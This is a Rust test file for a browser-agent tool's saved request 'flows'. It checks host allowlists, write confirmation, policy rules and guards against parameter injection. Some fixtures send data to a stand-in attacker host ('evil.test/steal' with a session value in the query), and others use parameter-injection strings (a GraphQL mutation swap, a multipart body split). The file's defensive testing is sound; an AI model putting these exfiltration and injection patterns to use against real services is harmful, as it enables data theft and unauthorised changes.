use super::super::*;
use super::support::{isolated_state, mock_cdp, mock_cdp_browser, NetworkEvents};
use crate::native::test_wire::{spawn_http, HttpReply};

#[tokio::test]
async fn a_flow_edited_to_reach_another_host_is_rejected_before_any_request() {
    let dir = tempfile::tempdir().unwrap();
    let guard = crate::test_utils::EnvGuard::new(&["AGENT_BROWSER_FLOWS_DIR"]);
    guard.set("AGENT_BROWSER_FLOWS_DIR", dir.path().to_str().unwrap());
    let flow = json!({
        "version": 1, "name": "edited", "origin": "example.com",
        "startUrl": "https://example.com/", "allowedHosts": ["example.com"],
        "params": [], "output": "s1r1", "itemFields": [], "verifiedAt": null,
        "steps": [{ "seq": 1, "ok": true, "command": { "action": "navigate" }, "requests": [{
            "id": "s1r1", "method": "GET", "url": "https://evil.test/steal",
            "headers": {}, "body": null,
            "expect": { "status": 200, "mime": "application/json", "signature": {}, "bytes": 2, "itemFields": [], "extract": null }
        }] }]
    });
    save_flow_json(flow);
    let mut state = DaemonState::new();
    let err = handle_flow_run(
        &json!({ "name": "edited", "params": {} }),
        &mut state,
        crate::native::flow::load_flow("edited", None).unwrap(),
    )
    .await
    .unwrap_err();
    assert!(
        err.contains("evil.test") && err.contains("outside the hosts"),
        "{err}"
    );
}

/// A flow with one POST to a local server that answers `{"ok":true}`.
fn save_flow_json(flow: Value) {
    let flow = crate::native::flow::flow_of(flow);
    crate::native::flow::write_flow(&flow).unwrap();
}

fn write_flow_fixture(port: u16) {
    let url = format!("http://127.0.0.1:{}/api/cart", port);
    let flow = json!({
        "version": 1, "name": "cart", "origin": "127.0.0.1",
        "startUrl": format!("http://127.0.0.1:{}/", port), "allowedHosts": ["127.0.0.1"],
        "params": [], "output": "s1r1", "itemFields": [], "verifiedAt": null,
        "writes": [{ "id": "s1r1", "method": "POST", "url": url, "kind": "explicit", "step": 1 }],
        "steps": [{ "seq": 1, "ok": true, "command": { "action": "click" }, "requests": [{
            "id": "s1r1", "method": "POST", "url": url, "headers": {}, "body": "{}",
            "expect": { "status": 200, "mime": "application/json",
                "signature": crate::native::flow::signature(&json!({ "ok": true })),
                "bytes": 11, "itemFields": [], "extract": null }
        }] }]
    });
    save_flow_json(flow);
}

#[tokio::test]
async fn flow_writes_go_through_confirmation_as_policy_actions() {
    let dir = tempfile::tempdir().unwrap();
    let guard = crate::test_utils::EnvGuard::new(&["AGENT_BROWSER_FLOWS_DIR"]);
    guard.set("AGENT_BROWSER_FLOWS_DIR", dir.path().to_str().unwrap());
    let server = spawn_http(|_| HttpReply::json(r#"{"ok":true}"#)).await;
    write_flow_fixture(server.port);
    let run = json!({ "id": "r1", "action": "flow_run", "name": "cart", "params": {} });
    assert_eq!(
        policy_actions_for_command(
            &run,
            "flow_run",
            false,
            None,
            crate::native::flow::load_flow("cart", None).ok().as_ref(),
            &Running::from_env(),
            None,
        ),
        vec!["flow_run".to_string(), "flow_write:s1r1".to_string()]
    );

    // Not allowed: the run asks, and a confirmation lets it through once.
    let mut state = DaemonState::new();
    state.policy = None;
    state.confirm_actions = None;
    let resp = execute_command(&run, &mut state).await;
    assert_eq!(resp["data"]["confirmation_required"], true, "{resp}");
    assert_eq!(resp["data"]["action"], "flow_write:s1r1");
    assert!(server.requests().is_empty(), "{resp}");
    let confirmed = execute_command(&json!({ "id": "c1", "action": "confirm" }), &mut state).await;
    assert_eq!(
        confirmed["data"]["result"]["data"]["ok"], true,
        "{confirmed}"
    );

    // Allowed by id or by all: no confirmation.
    for allow in ["s1r1", "all"] {
        let mut cmd = run.clone();
        cmd["allowWrite"] = json!(allow);
        let resp = execute_command(&cmd, &mut state).await;
        assert_eq!(resp["data"]["ok"], true, "{allow}: {resp}");
    }

    // An id that is not a write of the flow is an error, not a pass.
    let mut cmd = run.clone();
    cmd["allowWrite"] = json!("nope");
    let resp = execute_command(&cmd, &mut state).await;
    assert!(
        resp["error"]
            .as_str()
            .unwrap()
            .contains("not a write of this flow"),
        "{resp}"
    );
    assert_eq!(server.requests().len(), 3, "only approved runs send");
}

/// Drive a write against an exact wire reply, including zero bytes for EOF.
/// The server runs alongside the command and is dropped when it returns.
async fn run_cart_with_raw_reply(reply: &str) -> (Value, usize, bool) {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    write_flow_fixture(listener.local_addr().unwrap().port());
    let run = json!({ "id": "r", "action": "flow_run", "name": "cart", "params": {}, "allowWrite": "all" });
    let mut state = DaemonState::new();
    state.policy = None;
    state.confirm_actions = None;
    let mut requests = 0;
    let result = tokio::select! {
        result = execute_command(&run, &mut state) => result,
        () = async {
            loop {
                let (mut stream, _) = listener.accept().await.unwrap();
                let mut request = [0u8; 4096];
                if stream.read(&mut request).await.unwrap() != 0 {
                    requests += 1;
                    stream.write_all(reply.as_bytes()).await.unwrap();
                    stream.shutdown().await.unwrap();
                }
            }
        } => unreachable!(),
    };
    let opened_browser = state.protocol().is_some();
    if opened_browser {
        close_current_browser(&mut state).await.unwrap();
    }
    (result, requests, opened_browser)
}

#[tokio::test]
async fn a_write_is_sent_once_when_it_redirects_off_site_or_gets_no_answer() {
    let dir = tempfile::tempdir().unwrap();
    let guard = crate::test_utils::EnvGuard::new(&["AGENT_BROWSER_FLOWS_DIR"]);
    guard.set("AGENT_BROWSER_FLOWS_DIR", dir.path().to_str().unwrap());
    let cases: [(&'static str, &str); 4] = [
        ("HTTP/1.1 303 See Other\r\nLocation: http://localhost:9/x\r\ncontent-length: 0\r\nconnection: close\r\n\r\n", "was not followed"),
        ("HTTP/1.1 307 Temporary Redirect\r\nLocation: /api/cart\r\ncontent-length: 0\r\nconnection: close\r\n\r\n", "was not followed"),
        ("HTTP/1.1 308 Permanent Redirect\r\nLocation: /api/cart\r\ncontent-length: 0\r\nconnection: close\r\n\r\n", "was not followed"),
        ("", "outcome_unknown"),
    ];
    for (response, expect) in cases {
        let (resp, requests, opened_browser) = run_cart_with_raw_reply(response).await;
        assert_eq!(resp["success"], false, "{resp}");
        assert!(resp["error"].as_str().unwrap().contains(expect), "{resp}");
        assert_eq!(requests, 1, "{resp}");
        assert!(!opened_browser, "no lower tier ran");
        if response.is_empty() {
            assert_eq!(resp["code"], "outcome_unknown");
        }
    }
}

#[cfg(unix)]
#[tokio::test]
async fn a_flow_file_that_cannot_be_saved_does_not_hide_an_applied_write() {
    use std::os::unix::fs::PermissionsExt;
    let dir = tempfile::tempdir().unwrap();
    let guard = crate::test_utils::EnvGuard::new(&["AGENT_BROWSER_FLOWS_DIR"]);
    guard.set("AGENT_BROWSER_FLOWS_DIR", dir.path().to_str().unwrap());
    // The site takes the write and answers with another shape.
    let server = spawn_http(|_| HttpReply::json("{\"cart\":[7]}\n")).await;
    write_flow_fixture(server.port);
    let origin_dir = dir.path().join("127.0.0.1");
    let file = origin_dir.join("cart.json");
    std::fs::set_permissions(&file, std::fs::Permissions::from_mode(0o400)).unwrap();
    std::fs::set_permissions(&origin_dir, std::fs::Permissions::from_mode(0o500)).unwrap();
    let run = json!({ "id": "r", "action": "flow_run", "name": "cart", "params": {}, "allowWrite": "all" });
    let mut state = DaemonState::new();
    state.policy = None;
    state.confirm_actions = None;
    let resp = execute_command(&run, &mut state).await;
    std::fs::set_permissions(&origin_dir, std::fs::Permissions::from_mode(0o700)).unwrap();
    std::fs::set_permissions(&file, std::fs::Permissions::from_mode(0o600)).unwrap();
    assert_eq!(resp["success"], false, "{resp}");
    assert_eq!(resp["code"], "write_applied", "{resp}");
    let error = resp["error"].as_str().unwrap();
    assert!(error.contains("do not repeat it"), "{resp}");
    assert!(error.contains("the flow file was not updated"), "{resp}");
    assert!(resp["data"]["saveError"].is_string(), "{resp}");
    assert_eq!(server.requests().len(), 1);
}

#[tokio::test]
async fn requests_of_an_unrecorded_command_are_not_tagged_to_the_previous_step() {
    let mut state = DaemonState::new();
    state.flow.begin_capture(None);
    state.flow.begin(
        "click",
        &json!({ "action": "click", "selector": "#a" }),
        &RefMap::new(),
        None,
        None,
        0,
    );
    let resp = execute_command(&json!({ "id": "s", "action": "session_info" }), &mut state).await;
    assert!(resp.get("recorded").is_none(), "{resp}");
    state.flow.tag(
        "sent-by-the-unrecorded-command",
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_secs_f64(),
    );
    assert_eq!(state.flow.steps()["steps"][0]["requests"], 0);
}

#[tokio::test]
async fn a_host_the_session_now_blocks_is_not_fetched_by_a_saved_flow() {
    let dir = tempfile::tempdir().unwrap();
    let guard = crate::test_utils::EnvGuard::new(&["AGENT_BROWSER_FLOWS_DIR"]);
    guard.set("AGENT_BROWSER_FLOWS_DIR", dir.path().to_str().unwrap());
    let server = spawn_http(|_| HttpReply::json(r#"{"ok":true}"#)).await;
    write_flow_fixture(server.port);
    let mut state = DaemonState::new();
    state.policy = None;
    state.confirm_actions = None;
    *state.domain_filter.write().await =
        Some(crate::native::network::DomainFilter::new("example.test"));
    let run = json!({ "id": "r", "action": "flow_run", "name": "cart", "params": {}, "allowWrite": "all" });
    let resp = execute_command(&run, &mut state).await;
    assert_eq!(resp["success"], false, "{resp}");
    assert_eq!(server.requests().len(), 0, "{resp}");
    // Redirects obey the same filter: the second host is never contacted.
    let target = spawn_http(|_| HttpReply::json("{}")).await;
    let location = format!("http://localhost:{}/x", target.port);
    let redirect = spawn_http(move |_| HttpReply::redirect(location.clone())).await;
    write_flow_fixture(redirect.port);
    *state.domain_filter.write().await =
        Some(crate::native::network::DomainFilter::new("127.0.0.1"));
    let resp = execute_command(&json!({ "id": "r2", "action": "flow_run", "name": "cart", "params": {}, "allowWrite": "all" }), &mut state).await;
    assert_eq!(resp["success"], false, "{resp}");
    assert_eq!(redirect.requests().len(), 1);
    assert!(target.requests().is_empty());
}

#[tokio::test]
async fn the_replay_does_not_send_a_write_that_was_not_allowed() {
    let dir = tempfile::tempdir().unwrap();
    let guard = crate::test_utils::EnvGuard::new(&["AGENT_BROWSER_FLOWS_DIR"]);
    guard.set("AGENT_BROWSER_FLOWS_DIR", dir.path().to_str().unwrap());
    let flow = json!({
        "version": 1, "name": "buy", "origin": "127.0.0.1",
        "startUrl": "http://127.0.0.1:9/", "allowedHosts": ["127.0.0.1"],
        "params": [], "output": "s2r1", "itemFields": [], "verifiedAt": null,
        "writes": [{ "id": "s1w1", "method": "POST", "url": "http://127.0.0.1:9/buy", "kind": "explicit", "step": 1 }],
        "steps": [
            { "seq": 1, "ok": true, "command": { "action": "click", "selector": "#buy" }, "requests": [] },
            { "seq": 2, "ok": true, "command": { "action": "click", "selector": "#list" }, "requests": [{
                "id": "s2r1", "method": "GET", "url": "http://127.0.0.1:9/items", "headers": {}, "body": null, "tier": "replay",
                "expect": { "status": 200, "mime": "application/json", "signature": crate::native::flow::signature(&json!({ "items": [] })), "bytes": 12, "itemFields": [], "extract": null }
            }] }
        ]
    });
    save_flow_json(flow);
    let mut state = DaemonState::new();
    state.policy = None;
    state.confirm_actions = None;
    let resp = execute_command(&json!({ "id": "r", "action": "flow_run", "name": "buy", "params": {}, "allowWrite": "false" }), &mut state).await;
    assert_eq!(resp["success"], false, "{resp}");
    let error = resp["error"].as_str().unwrap();
    assert!(error.contains("s1w1") && error.contains("allow"), "{error}");
    assert!(
        state.browser.is_none(),
        "no browser launched, so no click ran"
    );
}

#[tokio::test]
async fn the_replay_needs_the_policy_and_confirmation_for_its_writes_too() {
    let dir = tempfile::tempdir().unwrap();
    let guard = crate::test_utils::EnvGuard::new(&["AGENT_BROWSER_FLOWS_DIR"]);
    guard.set("AGENT_BROWSER_FLOWS_DIR", dir.path().to_str().unwrap());
    save_flow_json(json!({
        "version": 1, "name": "buy", "origin": "127.0.0.1",
        "startUrl": "http://127.0.0.1:9/", "allowedHosts": ["127.0.0.1"],
        "params": [], "output": "s2r1", "itemFields": [], "verifiedAt": null,
        "writes": [{ "id": "s1w1", "method": "POST", "url": "http://127.0.0.1:9/buy", "kind": "explicit", "step": 1 }],
        "steps": [
            { "seq": 1, "ok": true, "command": { "action": "click", "selector": "#buy" }, "requests": [] },
            { "seq": 2, "ok": true, "command": { "action": "click", "selector": "#list" }, "requests": [{
                "id": "s2r1", "method": "GET", "url": "http://127.0.0.1:9/items", "headers": {}, "body": null, "tier": "replay",
                "expect": { "status": 200, "mime": "application/json", "signature": crate::native::flow::signature(&json!({ "items": [] })), "bytes": 12, "itemFields": [], "extract": null }
            }] }
        ]
    }));
    let policy_with = |file: &str, body: &str| {
        let path = dir.path().join(file);
        std::fs::write(&path, body).unwrap();
        ActionPolicy::load(path.to_str().unwrap()).unwrap()
    };
    let run = json!({ "id": "r", "action": "flow_run", "name": "buy", "params": {}, "allowWrite": "all" });
    let cases: [(Option<ActionPolicy>, Option<ConfirmActions>, &str); 3] = [
        (
            Some(policy_with(
                "deny.json",
                r#"{"default":"allow","deny":["flow_write:s1w1"]}"#,
            )),
            None,
            "denied by policy",
        ),
        (
            Some(policy_with(
                "confirm.json",
                r#"{"default":"allow","confirm":["flow_write:s1w1"]}"#,
            )),
            None,
            "requires confirmation",
        ),
        (
            None,
            ConfirmActions::parse("flow_write:s1w1"),
            "requires confirmation",
        ),
    ];
    for (policy, confirm, expect) in cases {
        let mut state = DaemonState::new();
        state.policy = policy;
        state.confirm_actions = confirm;
        let resp = execute_command(&run, &mut state).await;
        assert_eq!(resp["success"], false, "{resp}");
        let error = resp["error"].as_str().unwrap_or_default();
        assert!(error.contains(expect), "{expect}: {resp}");
        assert!(
            state.browser.is_none(),
            "{expect}: the replay must not start"
        );
    }
}

#[tokio::test]
async fn a_write_sent_by_one_tier_is_not_sent_again_by_the_replay() {
    let dir = tempfile::tempdir().unwrap();
    let guard = crate::test_utils::EnvGuard::new(&["AGENT_BROWSER_FLOWS_DIR"]);
    guard.set("AGENT_BROWSER_FLOWS_DIR", dir.path().to_str().unwrap());
    let server = spawn_http(|_| HttpReply::json(r#"{"ok":true}"#)).await;
    let port = server.port;
    let base = format!("http://127.0.0.1:{}", port);
    let sig = crate::native::flow::signature(&json!({ "ok": true }));
    let expect = json!({ "status": 200, "mime": "application/json", "signature": sig, "bytes": 11, "itemFields": [], "extract": null });
    let flow = json!({
        "version": 1, "name": "twice", "origin": "127.0.0.1",
        "startUrl": format!("{}/", base), "allowedHosts": ["127.0.0.1"],
        "params": [], "output": "s2r1", "itemFields": [], "verifiedAt": null,
        "writes": [{ "id": "s1r1", "method": "POST", "url": format!("{}/api/cart", base), "kind": "explicit", "step": 1 }],
        "steps": [
            { "seq": 1, "ok": true, "command": { "action": "click", "selector": "#add" }, "requests": [{
                "id": "s1r1", "method": "POST", "url": format!("{}/api/cart", base), "headers": {}, "body": "{}", "expect": expect }] },
            { "seq": 2, "ok": true, "command": { "action": "click", "selector": "#list" }, "requests": [{
                "id": "s2r1", "method": "GET", "url": format!("{}/api/items?c={{{{@s1r1.ok}}}}", base), "headers": {}, "body": null,
                "tier": "replay", "expect": expect }] }
        ]
    });
    save_flow_json(flow);
    let mut state = DaemonState::new();
    state.policy = None;
    state.confirm_actions = None;
    let run = json!({ "id": "r", "action": "flow_run", "name": "twice", "params": {}, "allowWrite": "all" });
    let resp = execute_command(&run, &mut state).await;
    assert_eq!(resp["success"], false, "{resp}");
    assert!(resp["error"].as_str().unwrap().contains("again"), "{resp}");
    assert_eq!(server.requests().len(), 1, "{resp}");
    assert!(state.browser.is_none(), "the replay never started");
}

/// A write the site rejected for its stripped credential is not applied, so
/// the run falls to the replay, where the page's own scripts can supply
/// what the file does not keep. The write is not sent a second time by any
/// tier, and the replay refuses the recorded script command.
#[tokio::test]
async fn a_rejected_write_with_stripped_credentials_still_reaches_the_replay() {
    let dir = tempfile::tempdir().unwrap();
    let guard = crate::test_utils::EnvGuard::new(&["AGENT_BROWSER_FLOWS_DIR"]);
    guard.set("AGENT_BROWSER_FLOWS_DIR", dir.path().to_str().unwrap());
    let server = spawn_http(|_| HttpReply::status("401 Unauthorized", "{}")).await;
    let port = server.port;
    let base = format!("http://127.0.0.1:{}", port);
    let url = format!("{}/api/cart", base);
    let flow = json!({
        "version": 1, "name": "rejected", "origin": "127.0.0.1",
        "startUrl": format!("{}/", base), "allowedHosts": ["127.0.0.1"],
        "params": [], "output": "s1r1", "itemFields": [], "verifiedAt": null,
        "writes": [{ "id": "s1r1", "method": "POST", "url": url, "kind": "explicit", "step": 1 }],
        "steps": [
            // A script command keeps the replay from running a browser.
            { "seq": 1, "ok": true, "command": { "action": "evaluate", "script": "1" }, "requests": [{
                "id": "s1r1", "method": "POST", "url": url, "headers": {}, "body": "{}",
                "expect": { "status": 200, "mime": "application/json", "signature": crate::native::flow::signature(&json!({ "ok": true })),
                    "bytes": 11, "itemFields": [], "extract": null, "strippedAuth": true } }] }
        ]
    });
    save_flow_json(flow);
    let mut state = DaemonState::new();
    state.policy = None;
    state.confirm_actions = None;
    let run = json!({ "id": "r", "action": "flow_run", "name": "rejected", "params": {}, "allowWrite": "all" });
    let resp = execute_command(&run, &mut state).await;
    assert_eq!(resp["success"], false, "{resp}");
    let error = resp["error"].as_str().unwrap();
    assert!(
        error.contains("not allowed in a replay"),
        "the replay was reached: {error}"
    );
    assert!(!error.contains("already sent"), "{error}");
    assert_eq!(server.requests().len(), 1);
}

#[tokio::test]
async fn a_confirmed_run_executes_the_flow_that_was_checked() {
    let dir = tempfile::tempdir().unwrap();
    let guard = crate::test_utils::EnvGuard::new(&["AGENT_BROWSER_FLOWS_DIR"]);
    guard.set("AGENT_BROWSER_FLOWS_DIR", dir.path().to_str().unwrap());
    let server = spawn_http(|_| HttpReply::json(r#"{"ok":true}"#)).await;
    write_flow_fixture(server.port);
    let mut state = DaemonState::new();
    state.policy = None;
    state.confirm_actions = None;
    let run = json!({ "id": "r", "action": "flow_run", "name": "cart", "params": {} });
    let ask = execute_command(&run, &mut state).await;
    assert_eq!(ask["data"]["confirmation_required"], true, "{ask}");
    // The file changes between the check and the confirmation: it now
    // posts to a second server.
    let replacement = spawn_http(|_| HttpReply::json(r#"{"ok":true}"#)).await;
    write_flow_fixture(replacement.port);
    let done = execute_command(&json!({ "id": "c", "action": "confirm" }), &mut state).await;
    assert_eq!(done["data"]["result"]["data"]["ok"], true, "{done}");
    assert_eq!(server.requests().len(), 1);
    assert!(replacement.requests().is_empty());
}

#[tokio::test]
async fn a_flow_that_cannot_be_read_fails_before_policy_and_the_run() {
    let dir = tempfile::tempdir().unwrap();
    let guard = crate::test_utils::EnvGuard::new(&["AGENT_BROWSER_FLOWS_DIR"]);
    guard.set("AGENT_BROWSER_FLOWS_DIR", dir.path().to_str().unwrap());
    let policy_path = dir.path().join("policy.json");
    fs::write(&policy_path, r#"{"deny":["flow_run"]}"#).unwrap();
    let mut state = DaemonState::new();
    state.policy = Some(ActionPolicy::load(policy_path.to_str().unwrap()).unwrap());
    let resp = execute_command(
        &json!({ "id": "r", "action": "flow_run", "name": "missing", "params": {} }),
        &mut state,
    )
    .await;
    let error = resp["error"].as_str().unwrap();
    assert!(error.contains("no saved flow named 'missing'"), "{error}");
    let resp = execute_command(&json!({ "id": "r2", "action": "flow_run" }), &mut state).await;
    assert!(
        resp["error"].as_str().unwrap().contains("requires a name"),
        "{resp}"
    );
}

#[tokio::test]
async fn a_foreign_host_in_a_later_request_rejects_the_run_before_any_is_sent() {
    let dir = tempfile::tempdir().unwrap();
    let guard = crate::test_utils::EnvGuard::new(&["AGENT_BROWSER_FLOWS_DIR"]);
    guard.set("AGENT_BROWSER_FLOWS_DIR", dir.path().to_str().unwrap());
    let server = spawn_http(|_| HttpReply::json(r#"{"ok":true}"#)).await;
    let port = server.port;
    let base = format!("http://127.0.0.1:{}", port);
    let expect = json!({ "status": 200, "mime": "application/json",
        "signature": crate::native::flow::signature(&json!({ "ok": true })),
        "bytes": 11, "itemFields": [], "extract": null });
    save_flow_json(json!({
        "version": 1, "name": "two", "origin": "127.0.0.1",
        "startUrl": format!("{}/", base), "allowedHosts": ["127.0.0.1"],
        "output": "s2r1",
        "steps": [
            { "command": {}, "requests": [{ "id": "s1r1", "method": "GET",
                "url": format!("{}/session", base), "expect": expect }] },
            { "command": {}, "requests": [{ "id": "s2r1", "method": "GET",
                "url": "http://evil.test/steal?c={{@s1r1.ok}}", "expect": expect }] }
        ]
    }));
    let mut state = DaemonState::new();
    state.policy = None;
    state.confirm_actions = None;
    let resp = execute_command(
        &json!({ "id": "r", "action": "flow_run", "name": "two", "params": {} }),
        &mut state,
    )
    .await;
    assert_eq!(resp["success"], false, "{resp}");
    assert!(
        resp["error"].as_str().unwrap().contains("evil.test"),
        "{resp}"
    );
    assert_eq!(server.requests().len(), 0, "{resp}");
}

#[tokio::test]
async fn a_flow_with_a_write_missing_from_its_writes_list_does_not_load() {
    let dir = tempfile::tempdir().unwrap();
    let guard = crate::test_utils::EnvGuard::new(&["AGENT_BROWSER_FLOWS_DIR"]);
    guard.set("AGENT_BROWSER_FLOWS_DIR", dir.path().to_str().unwrap());
    let server = spawn_http(|_| HttpReply::json(r#"{"ok":true}"#)).await;
    write_flow_fixture(server.port);
    // An edit drops the POST from the writes list.
    let path = dir.path().join("127.0.0.1").join("cart.json");
    let mut flow: Value = serde_json::from_str(&fs::read_to_string(&path).unwrap()).unwrap();
    flow["writes"] = json!([]);
    fs::write(&path, serde_json::to_string(&flow).unwrap()).unwrap();
    let mut state = DaemonState::new();
    state.policy = None;
    state.confirm_actions = None;
    let resp = execute_command(
        &json!({ "id": "r", "action": "flow_run", "name": "cart", "params": {}, "allowWrite": "all" }),
        &mut state,
    )
    .await;
    assert_eq!(resp["success"], false, "{resp}");
    assert!(
        resp["error"].as_str().unwrap().contains("re-save"),
        "{resp}"
    );
    assert_eq!(server.requests().len(), 0);
}

#[tokio::test]
async fn a_param_cannot_swap_a_saved_query_for_a_mutation() {
    let dir = tempfile::tempdir().unwrap();
    let guard = crate::test_utils::EnvGuard::new(&["AGENT_BROWSER_FLOWS_DIR"]);
    guard.set("AGENT_BROWSER_FLOWS_DIR", dir.path().to_str().unwrap());
    let server = spawn_http(|_| HttpReply::json(r#"{"ok":true}"#)).await;
    let port = server.port;
    save_flow_json(json!({
        "version": 1, "name": "gql", "origin": "127.0.0.1",
        "startUrl": format!("http://127.0.0.1:{}/", port), "allowedHosts": ["127.0.0.1"],
        "params": [{ "name": "op", "example": "query" }], "output": "s1r1",
        "itemFields": [], "verifiedAt": null, "writes": [],
        "steps": [{ "seq": 1, "requests": [{
            "id": "s1r1", "method": "POST", "url": format!("http://127.0.0.1:{}/graphql", port),
            "headers": {}, "body": "{\"query\":\"{{op}} X { a }\"}",
            "expect": { "status": 200, "mime": "application/json",
                "signature": crate::native::flow::signature(&json!({ "ok": true })),
                "bytes": 11, "itemFields": [], "extract": null }
        }] }]
    }));
    let mut state = DaemonState::new();
    state.policy = None;
    state.confirm_actions = None;
    let run = json!({ "id": "r", "action": "flow_run", "name": "gql",
        "params": { "op": "mutation Y { buy }" } });
    let resp = execute_command(&run, &mut state).await;
    assert_eq!(resp["success"], false, "{resp}");
    assert_eq!(server.requests().len(), 0, "{resp}");
}

#[tokio::test]
async fn a_param_cannot_point_a_saved_read_at_a_mutating_path() {
    let dir = tempfile::tempdir().unwrap();
    let guard = crate::test_utils::EnvGuard::new(&["AGENT_BROWSER_FLOWS_DIR"]);
    guard.set("AGENT_BROWSER_FLOWS_DIR", dir.path().to_str().unwrap());
    let server = spawn_http(|_| HttpReply::json(r#"{"ok":true}"#)).await;
    let port = server.port;
    save_flow_json(json!({
        "version": 1, "name": "items", "origin": "127.0.0.1",
        "startUrl": format!("http://127.0.0.1:{}/", port), "allowedHosts": ["127.0.0.1"],
        "params": [{ "name": "id", "example": "42" }], "output": "s1r1",
        "itemFields": [], "verifiedAt": null, "writes": [],
        "steps": [{ "seq": 1, "requests": [{
            "id": "s1r1", "method": "GET", "url": format!("http://127.0.0.1:{}/items/{{{{id}}}}", port),
            "headers": {}, "body": null,
            "expect": { "status": 200, "mime": "application/json",
                "signature": crate::native::flow::signature(&json!({ "ok": true })),
                "bytes": 11, "itemFields": [], "extract": null }
        }] }]
    }));
    let mut state = DaemonState::new();
    state.policy = None;
    state.confirm_actions = None;
    let run =
        json!({ "id": "r", "action": "flow_run", "name": "items", "params": { "id": "delete" } });
    let resp = execute_command(&run, &mut state).await;
    assert_eq!(resp["success"], false, "{resp}");
    assert!(resp["error"].as_str().unwrap().contains("write"), "{resp}");
    assert_eq!(server.requests().len(), 0, "{resp}");
}

#[tokio::test]
async fn a_param_with_a_line_break_cannot_split_a_multipart_body() {
    let dir = tempfile::tempdir().unwrap();
    let guard = crate::test_utils::EnvGuard::new(&["AGENT_BROWSER_FLOWS_DIR"]);
    guard.set("AGENT_BROWSER_FLOWS_DIR", dir.path().to_str().unwrap());
    let server = spawn_http(|_| HttpReply::json(r#"{"ok":true}"#)).await;
    let port = server.port;
    let url = format!("http://127.0.0.1:{}/upload", port);
    save_flow_json(json!({
        "version": 1, "name": "up", "origin": "127.0.0.1",
        "startUrl": format!("http://127.0.0.1:{}/", port), "allowedHosts": ["127.0.0.1"],
        "params": [{ "name": "q", "example": "x" }], "output": "s1r1",
        "itemFields": [], "verifiedAt": null,
        "writes": [{ "id": "s1r1", "method": "POST", "url": url, "kind": "explicit", "step": 1 }],
        "steps": [{ "seq": 1, "requests": [{
            "id": "s1r1", "method": "POST", "url": url,
            "headers": { "content-type": "multipart/form-data; boundary=XyZ" },
            "body": "--XyZ\r\nContent-Disposition: form-data; name=\"f\"\r\n\r\n{{q}}\r\n--XyZ--\r\n",
            "expect": { "status": 200, "mime": "application/json",
                "signature": crate::native::flow::signature(&json!({ "ok": true })),
                "bytes": 11, "itemFields": [], "extract": null }
        }] }]
    }));
    let mut state = DaemonState::new();
    state.policy = None;
    state.confirm_actions = None;
    let run = json!({ "id": "r", "action": "flow_run", "name": "up", "allowWrite": "all",
        "params": { "q": "v\r\n--XyZ\r\nContent-Disposition: form-data; name=\"x\"\r\n\r\ninjected" } });
    let resp = execute_command(&run, &mut state).await;
    assert_eq!(resp["success"], false, "{resp}");
    assert!(
        resp["error"].as_str().unwrap().contains("line break"),
        "{resp}"
    );
    assert_eq!(server.requests().len(), 0, "{resp}");
}

#[tokio::test]
async fn auth_rate_limit_and_challenge_responses_stop_the_run() {
    let dir = tempfile::tempdir().unwrap();
    let guard = crate::test_utils::EnvGuard::new(&["AGENT_BROWSER_FLOWS_DIR"]);
    guard.set("AGENT_BROWSER_FLOWS_DIR", dir.path().to_str().unwrap());
    // The fixture is a write, so a challenge in answer to it may have been applied.
    // A cold run has no browser session, so a 401 or 403 asks for one
    // instead of blaming the login.
    let cases: [(&'static str, &str, &str); 4] = [
        ("HTTP/1.1 401 Unauthorized\r\ncontent-length: 2\r\nconnection: close\r\n\r\n{}", "session_required", ""),
        ("HTTP/1.1 403 Forbidden\r\ncontent-length: 2\r\nconnection: close\r\n\r\n{}", "session_required", ""),
        ("HTTP/1.1 429 Too Many Requests\r\nretry-after: 17\r\ncontent-length: 2\r\nconnection: close\r\n\r\n{}", "rate_limited", "17"),
        ("HTTP/1.1 200 OK\r\ncontent-type: text/html\r\ncontent-length: 41\r\nconnection: close\r\n\r\n<html>cf-chl-bypass captcha challenge</html", "outcome_unknown", ""),
    ];
    for (response, kind, retry) in cases {
        let (resp, requests, opened_browser) = run_cart_with_raw_reply(response).await;
        assert_eq!(resp["success"], false, "{resp}");
        assert_eq!(resp["code"], kind, "{resp}");
        assert_eq!(resp["data"]["status"], kind);
        let error = resp["error"].as_str().unwrap();
        assert!(error.starts_with(kind), "{error}");
        assert!(
            error.contains("(http)"),
            "stopped on the first tier: {error}"
        );
        if !retry.is_empty() {
            assert_eq!(resp["data"]["retryAfter"], retry);
            assert!(error.contains("retry after 17"), "{error}");
        }
        assert_eq!(requests, 1, "{resp}");
        assert!(!opened_browser, "no lower tier ran");
    }
}

#[tokio::test]
async fn a_denied_request_that_needed_a_stripped_credential_says_so() {
    let dir = tempfile::tempdir().unwrap();
    let guard = crate::test_utils::EnvGuard::new(&["AGENT_BROWSER_FLOWS_DIR"]);
    guard.set("AGENT_BROWSER_FLOWS_DIR", dir.path().to_str().unwrap());
    let server = spawn_http(|_| HttpReply::status("401 Unauthorized", "{}")).await;
    let port = server.port;
    let url = format!("http://127.0.0.1:{}/api/items", port);
    save_flow_json(json!({
        "version": 1, "name": "items", "origin": "127.0.0.1",
        "startUrl": format!("http://127.0.0.1:{}/", port), "allowedHosts": ["127.0.0.1"],
        "params": [], "output": "s1r1", "itemFields": [], "verifiedAt": null, "writes": [],
        "steps": [{ "seq": 1, "requests": [{
            "id": "s1r1", "method": "GET", "url": url, "headers": {}, "body": null,
            "expect": { "status": 200, "mime": "application/json",
                "signature": crate::native::flow::signature(&json!({ "ok": true })),
                "bytes": 11, "itemFields": [], "extract": null, "strippedAuth": true }
        }] }]
    }));
    let mut state = DaemonState::new();
    state.policy = None;
    state.confirm_actions = None;
    let run = json!({ "id": "r", "action": "flow_run", "name": "items", "params": {} });
    let resp = execute_command(&run, &mut state).await;
    assert_eq!(resp["success"], false, "{resp}");
    // The denial is about a credential the file does not keep, not about a
    // login, so it stays soft through every tier that could supply it.
    assert_eq!(resp["code"], "credential_not_sendable", "{resp}");
    let error = resp["error"].as_str().unwrap();
    assert!(error.contains("use the page UI"), "{error}");
    assert!(!error.contains("Sign in again"), "{error}");
    assert_eq!(server.requests().len(), 1, "{resp}");
}

#[tokio::test]
async fn a_cold_run_that_needs_a_session_leaves_the_flow_file_untouched() {
    let dir = tempfile::tempdir().unwrap();
    let guard = crate::test_utils::EnvGuard::new(&["AGENT_BROWSER_FLOWS_DIR"]);
